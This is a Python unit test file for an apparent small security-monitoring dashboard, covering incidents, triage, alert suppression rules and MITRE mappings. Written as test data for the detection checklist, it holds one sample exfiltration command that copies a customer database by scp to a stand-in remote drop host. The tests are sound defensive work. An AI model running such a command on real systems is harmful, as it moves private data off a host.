import json
import sqlite3
import tempfile
import threading
import unittest
from datetime import datetime, timedelta
from pathlib import Path

from core import collector as collector_module
from core import alert as alert_store
from core import incident
from core.collector import AUDIT_LOG_FILE, LOG_FILE, UFW_LOG_FILE, default_log_files, follow_logs
from core.parser import parse_line, reset_state as reset_parser_state
from dashboard import app as dashboard_app
from dashboard import analyst_guidance
from dashboard import grouped_timeline_sections
from dashboard import mitre_attack
from dashboard import related_case_relation
from detection.engine import RULES, process_event, reset_state as reset_detectors
from investigation import correlation
from investigation.timeline import add_event, get_timeline, reset_state as reset_timeline
from main import timeline_from_alert


class BackendHardeningTests(unittest.TestCase):
    def setUp(self):
        self.tempdir = tempfile.TemporaryDirectory()
        self.db_file = Path(self.tempdir.name) / "minisoc.db"
        incident.configure_database(self.db_file)
        alert_store.configure_database(self.db_file)
        incident.reset_persistence()
        alert_store.reset_persistence()
        self.reset_runtime_state()

    def tearDown(self):
        self.tempdir.cleanup()

    def reset_runtime_state(self):
        reset_detectors()
        reset_parser_state()
        reset_timeline()
        correlation.reset_state()

    def test_detector_replay_stability_after_reset(self):
        first_run = self.replay_alert_types()
        second_run = self.replay_alert_types()

        self.assertEqual(first_run, second_run)
        self.assertIn("POSSIBLE_SESSION_HIJACK", first_run)
        self.assertIn("RECON_COMMAND_BURST", first_run)
        self.assertIn("POSSIBLE_DATA_EXFILTRATION", first_run)

    def test_live_mode_defaults_to_auth_and_ufw_logs(self):
        self.assertEqual(default_log_files(replay=True), (LOG_FILE,))
        self.assertEqual(
            default_log_files(replay=False),
            (LOG_FILE, UFW_LOG_FILE, AUDIT_LOG_FILE),
        )

    def test_demo_data_seeder_imports_and_exposes_plan(self):
        from scripts import seed_demo_data

        plan = seed_demo_data.build_demo_plan()

        self.assertEqual(plan["incidents"], 24)
        self.assertEqual(plan["suppressed_alerts"], 3)
        self.assertEqual(plan["validation_scenarios"], 10)
        self.assertIn("analyst.juan", plan["owners"])

    def test_severity_ranking(self):
        self.assertEqual(incident.highest_severity("LOW", "CRITICAL"), "CRITICAL")
        self.assertEqual(incident.highest_severity("HIGH", "MEDIUM"), "HIGH")
        self.assertEqual(incident.highest_status("OPEN", "INVESTIGATING"), "INVESTIGATING")

    def test_incident_persistence_after_restart(self):
        created = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        self.assertTrue(created["id"].startswith("CASE-"))
        self.assertNotEqual(created["id"], "203.0.113.10|analyst")

        case_id = created["id"]
        incident.incidents.clear()

        loaded = incident.get_incident(case_id)
        self.assertIsNotNone(loaded)
        self.assertEqual(loaded["id"], case_id)
        self.assertEqual(loaded["ip"], "203.0.113.10")
        self.assertEqual(loaded["user"], "analyst")

        legacy_lookup = incident.get_incident("203.0.113.10|analyst")
        self.assertEqual(legacy_lookup["id"], case_id)

        resolved = incident.resolve_incident(case_id)
        self.assertEqual(resolved["status"], "RESOLVED")

        incident.incidents.clear()
        reloaded = incident.get_incident(case_id)
        self.assertEqual(reloaded["status"], "RESOLVED")
        self.assertEqual(reloaded["resolution_reason"], "UNSET")

        incident.reset_persistence()
        incident.incidents.clear()
        self.assertEqual(incident.list_incidents(), [])

    def test_incident_note_lifecycle_is_persisted(self):
        created = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        updated = incident.add_note(created["id"], "Checked source host")

        self.assertEqual(updated["notes"][-1]["note"], "Checked source host")
        self.assertEqual(updated["history"][-1]["action"], "note")
        self.assertEqual(updated["history"][-1]["message"], "Checked source host")

        incident.incidents.clear()
        loaded = incident.get_incident(created["id"])
        self.assertEqual(loaded["notes"][-1]["note"], "Checked source host")
        self.assertEqual(loaded["history"][-1]["action"], "note")

    def test_new_incidents_include_default_checklist(self):
        generic = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        self.assertEqual(
            [item["name"] for item in generic["checklist"]],
            [
                "Review alert evidence",
                "Validate affected user and host",
                "Document analyst findings",
            ],
        )
        self.assertTrue(all(item["complete"] is False for item in generic["checklist"]))

    def test_exfiltration_confirmed_checklist_item_completion_persists(self):
        created = incident.update_incident(
            self.alert("DATA_EXFILTRATION_CONFIRMED", "CRITICAL"),
            [{"time": "10:00:00", "event": "DATA_EXFILTRATION_CONFIRMED"}],
            success=True,
            compromise=True,
        )

        self.assertEqual(
            [item["name"] for item in created["checklist"]],
            [
                "Verify user legitimacy: analyst",
                "Review executed command",
                "Validate destination",
                "Check for repeated attempts: 1",
                "Confirm privilege escalation context",
            ],
        )

        updated = incident.mark_checklist_item_complete(
            created["id"],
            "Validate destination",
        )
        checklist_by_name = {item["name"]: item for item in updated["checklist"]}
        self.assertTrue(checklist_by_name["Validate destination"]["complete"])

        incident.incidents.clear()
        loaded = incident.get_incident(created["id"])
        loaded_checklist = {item["name"]: item for item in loaded["checklist"]}
        self.assertTrue(loaded_checklist["Validate destination"]["complete"])

    def test_exfiltration_confirmed_checklist_includes_available_context(self):
        alert = self.alert("DATA_EXFILTRATION_CONFIRMED", "CRITICAL", user="socuser")
        alert["command"] = "scp /tmp/customer.db backup@203.0.113.10:/drop/"
        alert["remote_target"] = "backup@203.0.113.10:/drop/"
        alert["tool"] = "scp"
        alert["attempts"] = 3

        created = incident.update_incident(
            alert,
            [{"time": "10:00:00", "event": "DATA_EXFILTRATION_CONFIRMED"}],
            success=True,
            compromise=True,
        )

        self.assertEqual(
            [item["name"] for item in created["checklist"]],
            [
                "Verify user legitimacy: socuser",
                "Review executed command: scp /tmp/customer.db backup@203.0.113.10:/drop/",
                "Validate destination: backup@203.0.113.10:/drop/",
                "Check for repeated attempts: 3",
                "Confirm privilege escalation context",
            ],
        )

    def test_incident_owner_reopen_and_severity_lifecycle(self):
        created = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        assigned = incident.assign_owner(created["id"], "analyst1")
        self.assertEqual(assigned["owner"], "analyst1")
        self.assertEqual(assigned["history"][-1]["action"], "owner_changed")

        severity_updated = incident.override_severity(created["id"], "CRITICAL")
        self.assertEqual(severity_updated["severity"], "CRITICAL")
        self.assertEqual(severity_updated["history"][-1]["action"], "severity_changed")
        self.assertEqual(
            severity_updated["history"][-1]["message"],
            "Severity changed from MEDIUM to CRITICAL",
        )

        resolved = incident.resolve_incident(created["id"])
        self.assertEqual(resolved["status"], "RESOLVED")

        reopened = incident.reopen_incident(created["id"])
        self.assertEqual(reopened["status"], "OPEN")
        self.assertEqual(reopened["history"][-1]["action"], "reopened")

        incident.incidents.clear()
        loaded = incident.get_incident(created["id"])
        self.assertEqual(loaded["owner"], "analyst1")
        self.assertEqual(loaded["severity"], "CRITICAL")
        self.assertEqual(loaded["status"], "OPEN")

    def test_triage_fields_default_for_existing_rows(self):
        legacy_db = Path(self.tempdir.name) / "legacy-minisoc.db"
        with sqlite3.connect(legacy_db) as connection:
            connection.execute(
                """
                CREATE TABLE incidents (
                    case_number INTEGER PRIMARY KEY AUTOINCREMENT,
                    id TEXT UNIQUE,
                    legacy_id TEXT UNIQUE,
                    ip TEXT NOT NULL,
                    user TEXT NOT NULL,
                    alert_type TEXT NOT NULL,
                    severity TEXT NOT NULL,
                    owner TEXT NOT NULL DEFAULT '',
                    start TEXT NOT NULL,
                    end TEXT NOT NULL,
                    attempts INTEGER NOT NULL,
                    timeline TEXT NOT NULL,
                    status TEXT NOT NULL,
                    last_update TEXT NOT NULL,
                    notes TEXT NOT NULL,
                    history TEXT NOT NULL,
                    UNIQUE(ip, user)
                )
                """
            )
            connection.execute(
                """
                INSERT INTO incidents (
                    id, legacy_id, ip, user, alert_type, severity, owner, start,
                    end, attempts, timeline, status, last_update, notes, history
                )
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                """,
                (
                    "CASE-000001",
                    "203.0.113.10|analyst",
                    "203.0.113.10",
                    "analyst",
                    "SUSPICIOUS_LOGIN_NEW_IP",
                    "MEDIUM",
                    "",
                    "10:00:00",
                    "10:00:00",
                    1,
                    "[]",
                    "OPEN",
                    "2026-04-15 10:00:00",
                    "[]",
                    "[]",
                ),
            )
            connection.commit()

        incident.configure_database(legacy_db)
        loaded = incident.get_incident("CASE-000001")

        self.assertEqual(loaded["triage_recommendation"], "NEEDS_REVIEW")
        self.assertEqual(loaded["disposition"], "UNTRIAGED")
        self.assertEqual(loaded["resolution_reason"], "UNSET")

    def test_triage_fields_persist_across_reload(self):
        created = incident.update_incident(
            self.alert("SSH_BRUTE_FORCE_COMPROMISED", "CRITICAL"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=True,
        )
        incident.update_disposition(created["id"], "TRUE_POSITIVE")

        incident.incidents.clear()
        loaded = incident.get_incident(created["id"])

        self.assertEqual(loaded["triage_recommendation"], "LIKELY_TRUE_POSITIVE")
        self.assertEqual(loaded["disposition"], "TRUE_POSITIVE")
        self.assertEqual(loaded["resolution_reason"], "UNSET")

    def test_resolution_reason_persists_across_reload(self):
        created = incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )

        resolved = incident.resolve_incident(
            created["id"],
            resolution_reason="MALICIOUS_CONFIRMED",
        )

        self.assertEqual(resolved["status"], "RESOLVED")
        self.assertEqual(resolved["resolution_reason"], "MALICIOUS_CONFIRMED")

        incident.incidents.clear()
        loaded = incident.get_incident(created["id"])
        self.assertEqual(loaded["resolution_reason"], "MALICIOUS_CONFIRMED")

    def test_triage_recommendation_logic(self):
        cases = [
            ("ANY_CRITICAL", "CRITICAL", "LIKELY_TRUE_POSITIVE"),
            ("HOST_COMPROMISE_CRITICAL", "HIGH", "LIKELY_TRUE_POSITIVE"),
            ("MULTI_STAGE_INTRUSION", "HIGH", "LIKELY_TRUE_POSITIVE"),
            ("SSH_BRUTE_FORCE_COMPROMISED", "HIGH", "LIKELY_TRUE_POSITIVE"),
            ("LATERAL_MOVEMENT_SSH", "HIGH", "NEEDS_REVIEW"),
            ("PRIVILEGE_ESCALATION", "HIGH", "NEEDS_REVIEW"),
            ("PORT_SCAN", "HIGH", "NEEDS_REVIEW"),
            ("LOW_SIGNAL", "LOW", "LIKELY_FALSE_POSITIVE"),
            ("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM", "NEEDS_REVIEW"),
        ]

        for alert_type, severity, expected in cases:
            with self.subTest(alert_type=alert_type, severity=severity):
                alert = self.alert(alert_type, severity)
                self.assertEqual(incident.triage_recommendation(alert), expected)

    def test_priority_score_increases_for_high_attempt_count(self):
        alert = self.alert("SSH_BRUTE_FORCE", "HIGH")
        alert["attempts"] = 12

        priority = incident.compute_priority(alert)

        self.assertEqual(priority["score"], 80)
        self.assertEqual(priority["label"], "HIGH")

    def test_mitre_attack_known_alert_mappings(self):
        cases = {
            "SSH_BRUTE_FORCE": ("Credential Access", "T1110", "Brute Force"),
            "SSH_BRUTE_FORCE_COMPROMISED": ("Credential Access", "T1110", "Brute Force"),
            "SSH_PASSWORD_SPRAY": ("Credential Access", "T1110.003", "Password Spraying"),
            "PORT_SCAN": ("Reconnaissance", "T1046", "Network Service Discovery"),
            "PRIVILEGE_ESCALATION": (
                "Privilege Escalation",
                "T1548",
                "Abuse Elevation Control Mechanism",
            ),
            "SUSPICIOUS_LOGIN_NEW_IP": ("Initial Access", "T1078", "Valid Accounts"),
            "MULTI_STAGE_INTRUSION": ("Reconnaissance", "T1046", "Network Service Discovery"),
            "HOST_COMPROMISE_CRITICAL": (
                "Privilege Escalation",
                "T1548",
                "Abuse Elevation Control Mechanism",
            ),
            "LATERAL_MOVEMENT_SSH": ("Lateral Movement", "T1021.004", "SSH"),
            "PERSISTENCE_AUTHORIZED_KEYS": (
                "Persistence",
                "T1098.004",
                "SSH Authorized Keys",
            ),
            "PERSISTENCE_CRON": ("Persistence", "T1053.003", "Cron"),
            "PERSISTENCE_ADMIN_USER": ("Persistence", "T1136.001", "Local Account"),
            "SUSPICIOUS_OUTBOUND_CALLBACK": (
                "Command and Control",
                "T1095",
                "Non-Application Layer Protocol",
            ),
        }

        for alert_type, expected in cases.items():
            with self.subTest(alert_type=alert_type):
                mapping = mitre_attack(alert_type)
                self.assertEqual(
                    (mapping["tactic"], mapping["technique_id"], mapping["technique_name"]),
                    expected,
                )

    def test_mitre_attack_fallback_mapping(self):
        mapping = mitre_attack("UNKNOWN_ALERT")

        self.assertEqual(mapping["tactic"], "Unmapped")
        self.assertEqual(mapping["technique_id"], "N/A")
        self.assertEqual(mapping["technique_name"], "Unknown")

    def test_suppression_rule_persistence(self):
        rule = incident.create_suppression_rule(
            "SUSPICIOUS_LOGIN_NEW_IP",
            "analyst",
            "203.0.113.10",
            source_incident_id="CASE-000001",
        )
        duplicate = incident.create_suppression_rule(
            "SUSPICIOUS_LOGIN_NEW_IP",
            "analyst",
            "203.0.113.10",
            source_incident_id="CASE-000002",
        )

        self.assertEqual(rule["alert_type"], "SUSPICIOUS_LOGIN_NEW_IP")
        self.assertEqual(rule["user"], "analyst")
        self.assertEqual(rule["ip"], "203.0.113.10")
        self.assertEqual(duplicate["id"], rule["id"])

        incident.configure_database(self.db_file)
        rules = incident.list_suppression_rules()

        self.assertEqual(len(rules), 1)
        self.assertEqual(rules[0]["source_incident_id"], "CASE-000001")

    def test_suppression_rule_create_action_is_audited(self):
        rule = incident.create_suppression_rule(
            "SUSPICIOUS_LOGIN_NEW_IP",
            "analyst",
            "203.0.113.10",
            source_incident_id="CASE-000001",
            reason="Known scanner",
            expires_at="2999-01-01 00:00:00",
        )

        audit = incident.list_suppression_audit()

        self.assertEqual(len(audit), 1)
        self.assertEqual(audit[0]["rule_id"], rule["id"])
        self.assertEqual(audit[0]["action"], "created")
        self.assertEqual(audit[0]["alert_type"], "SUSPICIOUS_LOGIN_NEW_IP")
        self.assertEqual(audit[0]["user"], "analyst")
        self.assertEqual(audit[0]["ip"], "203.0.113.10")
        self.assertEqual(audit[0]["reason"], "Known scanner")
        self.assertEqual(audit[0]["expires_at"], "2999-01-01 00:00:00")
        self.assertEqual(audit[0]["source_incident_id"], "CASE-000001")

    def test_suppression_rule_delete_action_is_audited(self):
        rule = incident.create_suppression_rule(
            "SSH_BRUTE_FORCE",
            "operator",
            "203.0.113.11",
            reason="Temporary allowlist",
        )

        self.assertTrue(incident.delete_suppression_rule(rule["id"]))
        audit = incident.list_suppression_audit()

        self.assertEqual([entry["action"] for entry in audit], ["deleted", "created"])
        self.assertEqual(audit[0]["rule_id"], rule["id"])
        self.assertEqual(audit[0]["alert_type"], "SSH_BRUTE_FORCE")
        self.assertEqual(audit[0]["user"], "operator")
        self.assertEqual(audit[0]["ip"], "203.0.113.11")
        self.assertEqual(audit[0]["reason"], "Temporary allowlist")

    def test_suppression_rule_reason_and_expiration_default_for_existing_rows(self):
        legacy_db = Path(self.tempdir.name) / "legacy-suppression.db"
        with sqlite3.connect(legacy_db) as connection:
            connection.execute(
                """
                CREATE TABLE suppression_rules (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    alert_type TEXT NOT NULL,
                    user TEXT NOT NULL,
                    ip TEXT NOT NULL,
                    created_at TEXT NOT NULL,
                    source_incident_id TEXT NOT NULL DEFAULT '',
                    UNIQUE(alert_type, user, ip)
                )
                """
            )
            connection.execute(
                """
                INSERT INTO suppression_rules (
                    alert_type, user, ip, created_at, source_incident_id
                )
                VALUES (?, ?, ?, ?, ?)
                """,
                (
                    "SUSPICIOUS_LOGIN_NEW_IP",
                    "analyst",
                    "203.0.113.10",
                    "2026-04-15 10:00:00",
                    "CASE-000001",
                ),
            )
            connection.commit()

        incident.configure_database(legacy_db)
        rules = incident.list_suppression_rules()

        self.assertEqual(rules[0]["reason"], "")
        self.assertEqual(rules[0]["expires_at"], "")
        self.assertFalse(rules[0]["is_expired"])
        self.assertEqual(rules[0]["status"], "ACTIVE")
        self.assertIsNotNone(incident.is_alert_suppressed(self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM")))

    def test_suppression_rule_match_behavior_uses_exact_safe_scope(self):
        incident.create_suppression_rule(
            "SUSPICIOUS_LOGIN_NEW_IP",
            "analyst",
            "203.0.113.10",
        )

        matching = self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM")
        different_type = self.alert("SSH_BRUTE_FORCE", "HIGH")
        different_user = self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM", user="operator")
        different_ip = self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM", ip="203.0.113.11")

        self.assertIsNotNone(incident.is_alert_suppressed(matching))
        self.assertIsNone(incident.is_alert_suppressed(different_type))
        self.assertIsNone(incident.is_alert_suppressed(different_user))
        self.assertIsNone(incident.is_alert_suppressed(different_ip))

    def test_suppression_rule_active_vs_expired_matching(self):
        active = incident.create_suppression_rule(
            "SUSPICIOUS_LOGIN_NEW_IP",
            "analyst",
            "203.0.113.10",
            expires_at="2999-01-01 00:00:00",
        )
        expired = incident.create_suppression_rule(
            "SSH_BRUTE_FORCE",
            "operator",
            "203.0.113.11",
            expires_at="2000-01-01 00:00:00",
        )

        self.assertFalse(active["is_expired"])
        self.assertTrue(expired["is_expired"])
        self.assertEqual(expired["status"], "EXPIRED")
        self.assertIsNotNone(incident.is_alert_suppressed(self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM")))
        self.assertIsNone(
            incident.is_alert_suppressed(
                self.alert("SSH_BRUTE_FORCE", "HIGH", ip="203.0.113.11", user="operator")
            )
        )

    def test_suppressed_alert_does_not_create_or_update_incident(self):
        incident.create_suppression_rule(
            "SUSPICIOUS_LOGIN_NEW_IP",
            "analyst",
            "203.0.113.10",
        )
        suppressed = self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM")

        alert_store.save_alert(suppressed)
        updated = incident.update_incident(
            suppressed,
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        self.assertIsNone(updated)
        self.assertEqual(incident.list_incidents(), [])

        existing = incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH"),
            [{"time": "10:01:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )
        incident.create_suppression_rule_from_incident(existing["id"])
        suppressed_update = self.alert("SSH_BRUTE_FORCE", "CRITICAL")
        suppressed_update["attempts"] = 99
        suppressed_update["end"] = "10:05:00"

        updated_existing = incident.update_incident(
            suppressed_update,
            [{"time": "10:05:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )
        loaded = incident.get_incident(existing["id"])

        self.assertIsNone(updated_existing)
        self.assertEqual(loaded["severity"], "HIGH")
        self.assertEqual(loaded["attempts"], 1)
        self.assertEqual(loaded["end"], "10:00:00")

    def test_suppressed_alert_is_logged_with_rule_snapshot(self):
        rule = incident.create_suppression_rule(
            "SUSPICIOUS_LOGIN_NEW_IP",
            "analyst",
            "203.0.113.10",
            source_incident_id="CASE-000001",
            reason="Known scanner",
            expires_at="2999-01-01 00:00:00",
        )
        alert = self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM")

        updated = incident.update_incident(
            alert,
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )
        suppressed_alerts = incident.list_suppressed_alerts()

        self.assertIsNone(updated)
        self.assertEqual(len(suppressed_alerts), 1)
        self.assertEqual(suppressed_alerts[0]["alert_type"], "SUSPICIOUS_LOGIN_NEW_IP")
        self.assertEqual(suppressed_alerts[0]["severity"], "MEDIUM")
        self.assertEqual(suppressed_alerts[0]["user"], "analyst")
        self.assertEqual(suppressed_alerts[0]["ip"], "203.0.113.10")
        self.assertEqual(suppressed_alerts[0]["timestamp"], "2026-04-15 10:00:00")
        self.assertEqual(suppressed_alerts[0]["suppression_rule_id"], rule["id"])
        self.assertEqual(suppressed_alerts[0]["suppression_rule_reason"], "Known scanner")
        self.assertEqual(suppressed_alerts[0]["suppression_rule_expires_at"], "2999-01-01 00:00:00")
        self.assertEqual(suppressed_alerts[0]["source_incident_id"], "CASE-000001")
        self.assertEqual(suppressed_alerts[0]["payload"]["type"], "SUSPICIOUS_LOGIN_NEW_IP")

    def test_non_matching_alert_still_creates_and_updates_incident(self):
        incident.create_suppression_rule(
            "SUSPICIOUS_LOGIN_NEW_IP",
            "analyst",
            "203.0.113.10",
        )
        non_matching = self.alert(
            "SUSPICIOUS_LOGIN_NEW_IP",
            "MEDIUM",
            ip="203.0.113.11",
        )

        created = incident.update_incident(
            non_matching,
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        self.assertIsNotNone(created)
        self.assertTrue(created["id"].startswith("CASE-"))
        self.assertEqual(created["ip"], "203.0.113.11")

        escalated = self.alert(
            "HOST_COMPROMISE_CRITICAL",
            "CRITICAL",
            ip="203.0.113.11",
        )
        updated = incident.update_incident(
            escalated,
            [{"time": "10:02:00", "event": "privilege_escalation"}],
            success=True,
            compromise=True,
        )

        self.assertEqual(updated["id"], created["id"])
        self.assertEqual(updated["alert_type"], "HOST_COMPROMISE_CRITICAL")
        self.assertEqual(updated["severity"], "CRITICAL")
        self.assertEqual(updated["status"], "INVESTIGATING")

    def test_expired_suppression_rule_does_not_block_incident_creation_or_update(self):
        incident.create_suppression_rule(
            "SUSPICIOUS_LOGIN_NEW_IP",
            "analyst",
            "203.0.113.10",
            expires_at="2000-01-01 00:00:00",
        )

        created = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )
        updated = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "HIGH"),
            [{"time": "10:01:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        self.assertIsNotNone(created)
        self.assertEqual(updated["id"], created["id"])
        self.assertEqual(updated["severity"], "HIGH")

    def test_suppressed_alerts_page_loads_and_lists_entries(self):
        incident.create_suppression_rule(
            "SUSPICIOUS_LOGIN_NEW_IP",
            "analyst",
            "203.0.113.10",
            reason="Known scanner",
        )
        incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            rules_response = client.get("/suppression-rules")
            audit_response = client.get("/suppression-audit")
            suppressed_response = client.get("/suppressed-alerts")

        self.assertEqual(suppressed_response.status_code, 200)
        self.assertIn('href="/suppressed-alerts"', rules_response.get_data(as_text=True))
        self.assertIn('href="/suppressed-alerts"', audit_response.get_data(as_text=True))
        html = suppressed_response.get_data(as_text=True)
        self.assertIn("Suppressed Alerts", html)
        self.assertIn("Suppressed Alert Log", html)
        self.assertIn("SUSPICIOUS_LOGIN_NEW_IP", html)
        self.assertIn("MEDIUM", html)
        self.assertIn("Known scanner", html)
        self.assertIn("203.0.113.10", html)

    def test_dashboard_can_create_suppression_rule_from_incident_detail(self):
        created = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            detail_response = client.get(f"/incidents/{created['id']}")
            suppress_response = client.post(
                f"/incidents/{created['id']}/suppress",
                data={
                    "reason": "Known scanner",
                    "expires_at": "2999-01-01 00:00:00",
                },
            )

        self.assertEqual(detail_response.status_code, 200)
        detail_html = detail_response.get_data(as_text=True)
        self.assertIn("Suppress Matching Alerts", detail_html)
        self.assertIn('name="reason"', detail_html)
        self.assertIn('name="expires_at"', detail_html)
        self.assertEqual(suppress_response.status_code, 302)

        rules = incident.list_suppression_rules()
        self.assertEqual(len(rules), 1)
        self.assertEqual(rules[0]["alert_type"], created["alert_type"])
        self.assertEqual(rules[0]["user"], created["user"])
        self.assertEqual(rules[0]["ip"], created["ip"])
        self.assertEqual(rules[0]["source_incident_id"], created["id"])
        self.assertEqual(rules[0]["reason"], "Known scanner")
        self.assertEqual(rules[0]["expires_at"], "2999-01-01 00:00:00")
        self.assertEqual(rules[0]["status"], "ACTIVE")

    def test_suppression_rules_page_loads_and_is_linked(self):
        with dashboard_app.test_client() as client:
            page_response = client.get("/suppression-rules")
            dashboard_response = client.get("/")

        self.assertEqual(page_response.status_code, 200)
        html = page_response.get_data(as_text=True)
        self.assertIn("Suppression Rules", html)
        self.assertIn("No suppression rules are active.", html)
        self.assertIn(
            'href="/suppression-rules"',
            dashboard_response.get_data(as_text=True),
        )

    def test_suppression_audit_page_loads_and_lists_entries_newest_first(self):
        first = incident.create_suppression_rule(
            "SUSPICIOUS_LOGIN_NEW_IP",
            "analyst",
            "203.0.113.10",
            reason="Known scanner",
        )
        incident.delete_suppression_rule(first["id"])

        with dashboard_app.test_client() as client:
            rules_response = client.get("/suppression-rules")
            audit_response = client.get("/suppression-audit")

        self.assertEqual(audit_response.status_code, 200)
        self.assertIn('href="/suppression-audit"', rules_response.get_data(as_text=True))
        html = audit_response.get_data(as_text=True)
        self.assertIn("Suppression Audit", html)
        self.assertIn("Rule Lifecycle", html)
        self.assertIn("Known scanner", html)
        self.assertIn("SUSPICIOUS_LOGIN_NEW_IP", html)
        self.assertLess(html.index(">deleted<"), html.index(">created<"))

    def test_suppression_rules_page_lists_rules(self):
        created = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )
        incident.create_suppression_rule_from_incident(created["id"])

        with dashboard_app.test_client() as client:
            response = client.get("/suppression-rules")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("SUSPICIOUS_LOGIN_NEW_IP", html)
        self.assertIn("analyst", html)
        self.assertIn("203.0.113.10", html)
        self.assertIn(created["id"], html)
        self.assertIn("Never", html)
        self.assertIn("ACTIVE", html)
        self.assertIn("Unsuppress", html)

    def test_suppression_rule_delete_works(self):
        rule = incident.create_suppression_rule(
            "SUSPICIOUS_LOGIN_NEW_IP",
            "analyst",
            "203.0.113.10",
        )

        with dashboard_app.test_client() as client:
            response = client.post(f"/suppression-rules/{rule['id']}/delete")

        self.assertEqual(response.status_code, 302)
        self.assertEqual(incident.list_suppression_rules(), [])
        self.assertFalse(incident.delete_suppression_rule(rule["id"]))

    def test_deleted_suppression_rule_no_longer_suppresses_alerts(self):
        rule = incident.create_suppression_rule(
            "SUSPICIOUS_LOGIN_NEW_IP",
            "analyst",
            "203.0.113.10",
        )
        self.assertIsNotNone(
            incident.update_incident(
                self.alert("SSH_BRUTE_FORCE", "HIGH"),
                [{"time": "10:00:00", "event": "failed_login"}],
                success=False,
                compromise=False,
            )
        )
        self.assertTrue(incident.delete_suppression_rule(rule["id"]))

        alert = self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM")
        self.assertIsNone(incident.is_alert_suppressed(alert))
        updated = incident.update_incident(
            alert,
            [{"time": "10:01:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        self.assertIsNotNone(updated)
        self.assertEqual(updated["alert_type"], "SUSPICIOUS_LOGIN_NEW_IP")
        self.assertEqual(updated["severity"], "HIGH")

    def test_dashboard_note_and_resolve_use_incident_lifecycle(self):
        created = incident.update_incident(
            self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM"),
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            note_response = client.post(
                f"/incidents/{created['id']}/note",
                data={"note": "Dashboard analyst note"},
            )
            resolve_response = client.post(
                f"/incidents/{created['id']}/resolve",
                data={"resolution_reason": "AUTHORIZED_ACTIVITY"},
            )

        self.assertEqual(note_response.status_code, 302)
        self.assertEqual(resolve_response.status_code, 302)

        loaded = incident.get_incident(created["id"])
        self.assertEqual(loaded["status"], "RESOLVED")
        self.assertEqual(loaded["resolution_reason"], "AUTHORIZED_ACTIVITY")
        self.assertEqual(
            [note["note"] for note in loaded["notes"]],
            ["Dashboard analyst note", "Resolved from dashboard"],
        )
        self.assertEqual(
            [entry["action"] for entry in loaded["history"][-2:]],
            ["note", "resolved"],
        )

    def test_incident_detail_shows_mitre_and_pdf_export(self):
        created = incident.update_incident(
            self.alert("SSH_BRUTE_FORCE", "HIGH"),
            [{"time": "10:00:00", "event": "failed_login"}],
            success=False,
            compromise=False,
        )
        incident.assign_owner(created["id"], "tier1")
        incident.add_note(created["id"], "Reviewed authentication source")

        with dashboard_app.test_client() as client:
            detail_response = client.get(f"/incidents/{created['id']}")
            pdf_response = client.get(f"/incidents/{created['id']}/report.pdf")

        detail_html = detail_response.get_data(as_text=True)
        self.assertEqual(detail_response.status_code, 200)
        self.assertIn("Credential Access", detail_html)
        self.assertIn("MITRE Tactic", detail_html)
        self.assertIn("MITRE Technique", detail_html)
        self.assertIn("T1110", detail_html)
        self.assertIn("Brute Force", detail_html)
        self.assertIn("Export PDF Report", detail_html)
        self.assertIn("Resolution Reason", detail_html)
        self.assertIn('name="resolution_reason"', detail_html)
        self.assertIn("MALICIOUS_CONFIRMED", detail_html)
        self.assertIn("UNSET", detail_html)

        self.assertEqual(pdf_response.status_code, 200)
        self.assertEqual(pdf_response.mimetype, "application/pdf")
        self.assertTrue(pdf_response.data.startswith(b"%PDF-"))
